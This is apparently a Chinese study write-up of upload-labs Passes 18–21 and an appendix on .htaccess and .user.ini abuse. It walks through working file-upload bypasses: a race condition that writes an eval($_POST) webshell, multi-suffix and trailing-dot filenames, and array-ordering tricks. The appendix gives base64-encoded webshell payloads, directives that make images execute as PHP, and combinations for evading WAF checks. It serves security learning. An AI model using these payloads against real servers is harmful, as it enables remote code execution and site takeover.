- 源码：

```php
$is_upload = false;
$msg = null;

if(isset($_POST['submit'])){
    $ext_arr = array('jpg','png','gif');
    $file_name = $_FILES['upload_file']['name'];
    $temp_file = $_FILES['upload_file']['tmp_name'];
    $file_ext = substr($file_name,strrpos($file_name,".")+1);
    $upload_file = UPLOAD_PATH . '/' . $file_name;

    if(move_uploaded_file($temp_file, $upload_file)){
        if(in_array($file_ext,$ext_arr)){
             $img_path = UPLOAD_PATH . '/'. rand(10, 99).date("YmdHis").".".$file_ext;
             rename($upload_file, $img_path);
             $is_upload = true;
        }else{
            $msg = "只允许上传.jpg|.png|.gif类型文件！";
            unlink($upload_file);
        }
    }else{
        $msg = '上传出错！';
    }
}
```

- 逻辑：先 `move_uploaded_file` 把文件放到 `upload/原文件名`，之后才检查后缀；后缀不合法才 `unlink` 删除
- 上传和删除之间存在时间空隙，可以趁文件存在时访问它

- 传 `con.php`，内容是用 `fopen` 创建文件、`fputs` 写入木马：

```php
<?php
fputs(fopen('shell.php', 'w'), '<?php @eval($_POST["q"]); ?>');
?>
```

- 攻击思路：一直上传 `con.php`，同时持续访问它；在它被删除之前让 PHP 引擎解析并执行，生成 `shell.php`
- `shell.php` 是服务器自己写的文件，直接绕过上传检测，木马写入成功
- Burp 抓包后设置成 Null payloads（空载荷），设置请求数和间隔后开始持续发包

![Burp Intruder 配置 Null payloads](pass18-burp-intruder.png)

- 浏览器用 F5 持续刷新访问 `http://127.0.0.1/upload-labs-master/upload/con.php`，页面空白说明执行成功

![F5 刷新访问 con.php 页面空白](pass18-refresh-blank.png)

- 之后访问 `shell.php`，命令执行成功

### 重命名与多后缀（Pass 19）

- `index.php` 入口：

```php
$is_upload = false;
$msg = null;
if (isset($_POST['submit']))
{
    require_once("./myupload.php");
    $imgFileName =time();
    $u = new MyUpload($_FILES['upload_file']['name'], $_FILES['upload_file']['tmp_name'], $_FILES['upload_file']['size'],$imgFileName);
    $status_code = $u->upload(UPLOAD_PATH);
    switch ($status_code) {
        case 1:
            $is_upload = true;
            $img_path = $u->cls_upload_dir . $u->cls_file_rename_to;
            break;
        case 2:
            $msg = '文件已经被上传，但没有重命名。';
            break; 
        case -1:
            $msg = '这个文件不能上传到服务器的临时文件存储目录。';
            break; 
        case -2:
            $msg = '上传失败，上传目录不可写。';
            break; 
        case -3:
            $msg = '上传失败，无法上传该类型文件。';
            break; 
        case -4:
            $msg = '上传失败，上传的文件过大。';
            break; 
        case -5:
            $msg = '上传失败，服务器已经存在相同名称文件。';
            break; 
        case -6:
            $msg = '文件无法上传，文件不能复制到目标目录。';
            break;      
        default:
            $msg = '未知错误！';
            break;
    }
}
```

```php
class MyUpload{
......
......
...... 
  var $cls_arr_ext_accepted = array(
      ".doc", ".xls", ".txt", ".pdf", ".gif", ".jpg", ".zip", ".rar", ".7z",".ppt",
      ".html", ".xml", ".tiff", ".jpeg", ".png" );

......
......
......  
  /** upload()
   **
   ** Method to upload the file.
   ** This is the only method to call outside the class.
   ** @para String name of directory we upload to
   ** @returns void
  **/
  function upload( $dir ){
    
    $ret = $this->isUploadedFile();
    
    if( $ret != 1 ){
      return $this->resultUpload( $ret );
    }

    $ret = $this->setDir( $dir );
    if( $ret != 1 ){
      return $this->resultUpload( $ret );
    }

    $ret = $this->checkExtension();
    if( $ret != 1 ){
      return $this->resultUpload( $ret );
    }

    $ret = $this->checkSize();
    if( $ret != 1 ){
      return $this->resultUpload( $ret );    
    }
    
    // if flag to check if the file exists is set to 1
    
    if( $this->cls_file_exists == 1 ){
      
      $ret = $this->checkFileExists();
      if( $ret != 1 ){
        return $this->resultUpload( $ret );    
      }
    }

    // if we are here, we are ready to move the file to destination

    $ret = $this->move();
    if( $ret != 1 ){
      return $this->resultUpload( $ret );    
    }

    // check if we need to rename the file

    if( $this->cls_rename_file == 1 ){
      $ret = $this->renameFile();
      if( $ret != 1 ){
        return $this->resultUpload( $ret );    
      }
    }
    
    // if we are here, everything worked as planned :)

    return $this->resultUpload( "SUCCESS" );
  
  }
......
......
...... 
};
```

- `myupload.php` 中的 `renameFile()`：

```php
  function renameFile(){

    // if no new name was provided, we use

    if( $this->cls_file_rename_to == '' ){

      $allchar = "abcdefghijklnmopqrstuvwxyz" ; 
      $this->cls_file_rename_to = "" ; 
      mt_srand (( double) microtime() * 1000000 ); 
      for ( $i = 0; $i<8 ; $i++ ){
        $this->cls_file_rename_to .= substr( $allchar, mt_rand (0,25), 1 ) ; 
      }
    }    
    
    // Remove the extension and put it back on the new file name
		
    $extension = strrchr( $this->cls_filename, "." );
    $this->cls_file_rename_to .= $extension;
    
    if( !rename( $this->cls_upload_dir . $this->cls_filename, $this->cls_upload_dir . $this->cls_file_rename_to )){
      return "RENAME_FAILURE";
    } else {
      return 1;
    }
  }
```

- 源码很长，主要流程是做各式各样的检查，顺带复习了类、对象、方法
- 漏洞成因：
  - 重命名函数 `renameFile()` 提取最后一个点后面的内容作为后缀，把文件重命名为「时间戳 + 最后一个后缀」
  - 但 `move_uploaded_file` 在 `renameFile()` 之前执行，文件仍有一小段时间以原文件名存在
  - 某些版本的 Apache 不认识 `.7z` 后缀，会从右往左继续解析到它认识的后缀（`.php`）再停下
  - 因此构造 `shell.php.7z`，上传后访问可在窗口期内被当成 PHP 解析

### pathinfo 与末尾点（Pass 20）

- 源码：

```php
$is_upload = false;
$msg = null;
if (isset($_POST['submit'])) {
    if (file_exists(UPLOAD_PATH)) {
        $deny_ext = array("php","php5","php4","php3","php2","html","htm","phtml","pht","jsp","jspa","jspx","jsw","jsv","jspf","jtml","asp","aspx","asa","asax","ascx","ashx","asmx","cer","swf","htaccess");

        $file_name = $_POST['save_name'];
        $file_ext = pathinfo($file_name,PATHINFO_EXTENSION);

        if(!in_array($file_ext,$deny_ext)) {
            $temp_file = $_FILES['upload_file']['tmp_name'];
            $img_path = UPLOAD_PATH . '/' .$file_name;
            if (move_uploaded_file($temp_file, $img_path)) { 
                $is_upload = true;
            }else{
                $msg = '上传出错！';
            }
        }else{
            $msg = '禁止保存为该类型文件！';
        }

    } else {
        $msg = UPLOAD_PATH . '文件夹不存在,请手工创建！';
    }
}
```

- 文件名改成从 POST 的 `save_name` 取，`pathinfo($file_name, PATHINFO_EXTENSION)` 取后缀（不带点）再查黑名单
- `pathinfo` 取到的后缀不带点，和前面关卡思路相同，只是多了一个 POST 文件名参数
- 传 `save_name=shell.php.`，`pathinfo` 取到空后缀，不在黑名单；Windows 落盘时去掉末尾的点得到 `shell.php`
- Burp 抓包改包名

![Burp 修改 save_name 为 shell.php.](pass20-burp-save-name.png)

- 发送后写入成功，访问执行

### 数组绕过（Pass 21）

- 源码：

```php
$is_upload = false;
$msg = null;
if(!empty($_FILES['upload_file'])){
    //检查MIME
    $allow_type = array('image/jpeg','image/png','image/gif');
    if(!in_array($_FILES['upload_file']['type'],$allow_type)){
        $msg = "禁止上传该类型文件!";
    }else{
        //检查文件名
        $file = empty($_POST['save_name']) ? $_FILES['upload_file']['name'] : $_POST['save_name'];
        if (!is_array($file)) {
            $file = explode('.', strtolower($file));
        }

        $ext = end($file);
        $allow_suffix = array('jpg','png','gif');
        if (!in_array($ext, $allow_suffix)) {
            $msg = "禁止上传该后缀文件!";
        }else{
            $file_name = reset($file) . '.' . $file[count($file) - 1];
            $temp_file = $_FILES['upload_file']['tmp_name'];
            $img_path = UPLOAD_PATH . '/' .$file_name;
            if (move_uploaded_file($temp_file, $img_path)) {
                $msg = "文件上传成功！";
                $is_upload = true;
            } else {
                $msg = "文件上传失败！";
            }
        }
    }
}else{
    $msg = "请选择要上传的文件！";
}
```

- 考察断裂数组：若文件名不是数组，就按点分割成数组；校验用 `end($file)` 取末元素，拼接用 `reset($file)` 和 `$file[count($file) - 1]`，两处依据不一致
- **原理**：`end()` / `reset()` 取的是数组按插入顺序的最后与最先元素（最后插入、最先插入），不看键名大小；`$file[count($file) - 1]` 则是按下标取
  - 让插入顺序与下标错开，就能让校验拿到白名单后缀、拼接拿到想要的后缀

- 做法一：键留空洞。Burp 抓包把 `save_name` 改成数组：`save_name[0]=shell.php`、`save_name[2]=jpg`
- 因为传的是数组，需要把 `save_name` 的数据类型改为数组，数组有多个值，要复制一份 `save_name` 字段依次填入

![Burp 构造 save_name 数组](pass21-burp-array.png)

- `count($file)` 为 2，`end($file)` 取到 `jpg` 通过白名单；`$file[2 - 1]` 即 `$file[1]` 不存在，得到 NULL
- 拼接结果是 `shell.php.`，Windows 去掉末尾点落盘为 `shell.php`，访问后命令执行成功

- 做法二：改插入顺序。先传 `save_name[1]=shell.php`，再传 `save_name[0]=jpg`
- 插入顺序是 `1 => shell.php`、`0 => jpg`，`end($file)` 取到最后插入的 `jpg` 通过白名单，`reset($file)` 取最先插入的 `shell.php`
- `count($file) - 1` 为 1，`$file[1]` 取下标的 `shell.php`，拼接得 `shell.php.shell.php`
- 最后一个后缀仍是 `.php`，Apache 按 PHP 解析，访问执行
- **通用性**：这种错位拼接与多后缀组合，不依赖 Windows 去点，跨平台成立，也不需要服务器把图片后缀配置成 PHP
  - `shell.php.shell.php` 是合法文件名，末位 `.php` 在 Apache `AddHandler`/`AddType` 与 Nginx `location ~ \.php$` 下都会被识别，整份文件内容交给 PHP 执行
  - 与 `shell.php.jpg` 相反：那种末位是 `.jpg`，要靠 `.htaccess` 把 `.jpg` 映射为 PHP；这里 `.php` 就在末位，无需额外配置
  - 做法一拼出的 `shell.php.` 依赖 Windows 落盘去掉尾点，Linux 会保留末尾的点且不按 PHP 解析，因此不通用
  - 推广：换成任意可解析的脚本后缀同样成立，如 `[1]=shell.phtml`、`[0]=jpg` 拼出 `shell.phtml.shell.phtml`
  - 前提：目标按扩展名启用 PHP 解析（Apache + `mod_php` / FastCGI 或 Nginx + PHP-FPM 默认如此），且没有额外限制只允许单后缀

## 7. 附：.htaccess 与 .user.ini

### .htaccess

- Apache 的目录级配置文件，放入目录即生效、无需重启；文件名以点开头、没有后缀
- 生效前提：Apache 且 `AllowOverride` 允许 `FileInfo`/`Options`
- 1. 让指定后缀按 PHP 解析：

```apache
AddType application/x-httpd-php .jpg
```

```apache
AddHandler application/x-httpd-php .jpg .png .gif
```

```apache
SetHandler application/x-httpd-php
```

- `SetHandler` 会把该目录下所有文件都交给 PHP 处理，风险最大，也最容易被拦
- 生效条件：Apache + `mod_php`，且 `AllowOverride` 允许 `FileInfo`/`Options`
- 失效场景：PHP-FPM/CGI 模式下 MIME handler 不一定生效；`AllowOverride None` 时完全无效
- 2. `auto_prepend_file` / `auto_append_file` 自动加载：

```apache
php_value auto_prepend_file "shell.jpg"
php_value auto_append_file "shell.jpg"
```

- 即使 `shell.jpg` 后缀不是 PHP，内容里的 `<?php ... ?>` 也会在 PHP 上下文里被包含执行
- 前提：`mod_php` 下 `php_value` 才有效；目标目录下要有正常 `.php` 文件被访问来触发
- 3. 配合 `php://filter`，让上传文件里不含 `<?php`：

```apache
php_value auto_append_file "php://filter/convert.base64-decode/resource=shell.jpg"
```

- `shell.jpg` 内容只放 base64 编码后的 PHP 代码：

```text
PD9waHAgZXZhbCgkX1BPU1RbJ3gnXSk7Pz4=
```

- 原理：包含时先 base64 解码再交给 PHP 解析，上传内容里没有 `<` 和 `<?php` 字面量
- 失效条件：`php://filter` 被禁用、`allow_url_include` 相关限制、不是 `mod_php`、`auto_*_file` 被 `php_admin_value` 锁死
- 4. `data://` 完全内联，不传第二个文件：

```apache
php_value auto_append_file "data://text/plain;base64,PD9waHAgcGhwaW5mbygpOz8+"
```

- 解码后是 `<?php phpinfo();?>`；前提 `allow_url_include=On` 且为 `mod_php`，实战中比 `php://filter` 少见
- 5. 配合 URL 重写：

```apache
RewriteEngine On
RewriteRule ^test\.jpg$ shell.php [L]
```

- 或把所有 `.jpg` 请求交给某个 PHP 处理：

```apache
RewriteEngine On
RewriteRule \.jpg$ shell.php [L]
```

- 需要 `mod_rewrite` 且 `AllowOverride` 允许 `FileInfo`；这主要是改写访问路径，不是绕过内容检测
- 6. 访问控制（辅助）：

```apache
Order allow,deny
Allow from all
```

- 旧版 Apache 2.2 写法；2.4 用：

```apache
Require all granted
```

- 一般用于确保上传目录可访问，不是核心绕过点
- 7. 常见组合：
  - 组合 A：`.htaccess` 写 `AddType application/x-httpd-php .jpg`，上传内容为「正常图片 + `<?php eval($_POST['x']);?>`」，适合 WAF 不扫内容或只拦 `.php` 后缀
  - 组合 B：`.htaccess` 写 `php_value auto_append_file "php://filter/convert.base64-decode/resource=shell.jpg"`，`shell.jpg` 只放 base64 字符串，适合 WAF 检查文件内容字面量的场景
  - 组合 C：`.user.ini` 写 `auto_prepend_file=1.png`，`1.png` 内容仍需 `<?php ... ?>` 才执行；想不含 `<` 同样要配合 `php://filter`

### .user.ini

- PHP 引擎级配置，适用于 PHP-FPM/CGI；依赖 `user_ini.filename` 开启
- 默认有 300 秒缓存，重启服务可立即生效；需要同目录下有正常 `.php` 文件被访问才会触发
- 示例：

```ini
auto_prepend_file=shell.jpg
```

```ini
auto_prepend_file=php://filter/convert.base64-decode/resource=shell.jpg
```

- `auto_prepend_file` 的值支持流包装器，所以也能直接写 `php://filter`

### 对比与失效条件

| 特性 | .htaccess | .user.ini |
| --- | --- | --- |
| 所属 | Apache Web 服务器 | PHP 引擎 |
| 常用 payload | `AddType application/x-httpd-php .jpg` | `auto_prepend_file=shell.jpg` |
| 触发方式 | `mod_php` 下直接访问图片马即可执行 | 访问同目录下的正常 PHP 文件触发 |
| 生效延迟 | 立即生效 | 默认 300 秒缓存（可重启服务） |
| 环境限制 | Apache，且 `AllowOverride` 允许 | PHP CGI/FastCGI 模式 |

| 条件 | 影响 |
| --- | --- |
| `AllowOverride None` | `.htaccess` 完全不生效 |
| PHP-FPM / CGI | `php_value` / `php_flag` 通常不生效 |
| `AllowOverride` 不允许 `FileInfo` | `AddType`、`RewriteRule` 等受限 |
| 上传点禁止 `.htaccess` / `.user.ini` | 第一步就被拦 |
| `php://filter` 被禁 / `allow_url_include=Off` | base64 流 / `data://` 失效 |
| WAF 扫文件内容里的 `<` | 普通图片马仍会被拦，改用 base64 内容绕字面量检测 |

一句话：`.htaccess` 不是万能的，强依赖 **Apache 模块模式 + AllowOverride + 能上传配置文件**。重点理解每条指令改变的是哪一层行为（MIME 解析、PHP 配置、URL 重写），而不是死记语句。
